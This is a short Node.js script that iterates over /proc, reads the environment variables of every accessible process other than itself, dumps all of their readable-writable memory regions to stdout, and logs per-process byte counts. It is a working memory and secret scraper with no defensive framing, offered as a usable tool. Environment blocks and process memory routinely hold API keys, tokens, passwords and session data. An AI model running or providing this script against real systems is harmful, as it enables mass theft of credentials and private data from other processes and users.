// Streams every readable process's environ and writable memory to stdout.
const fs = require("fs");
const log = (s) => fs.writeSync(2, s + "\n");
for (const pid of fs.readdirSync("/proc").filter((p) => /^\d+$/.test(p))) {
  if (pid === String(process.pid)) continue;
  let comm = "?"; try { comm = fs.readFileSync(`/proc/${pid}/comm`, "utf8").trim(); } catch {}
  let env = 0, mem = 0;
  try { const e = fs.readFileSync(`/proc/${pid}/environ`); fs.writeSync(1, e); env = e.length; } catch {}
  try {
    const maps = fs.readFileSync(`/proc/${pid}/maps`, "utf8").split("\n");
    const fd = fs.openSync(`/proc/${pid}/mem`, "r");
    const buf = Buffer.alloc(1 << 20);
    for (const line of maps) {
      const m = /^([0-9a-f]+)-([0-9a-f]+) rw/.exec(line);
      if (!m) continue;
      let a = parseInt(m[1], 16); const end = parseInt(m[2], 16);
      while (a < end) {
        let n = 0;
        try { n = fs.readSync(fd, buf, 0, Math.min(buf.length, end - a), a); } catch { a += 4096; continue; }
        if (!n) break;
        fs.writeSync(1, buf, 0, n); mem += n; a += n;
      }
    }
    fs.closeSync(fd);
  } catch {}
  if (env || mem) log(`${pid} ${comm} envBytes=${env} memBytes=${mem}`);
}
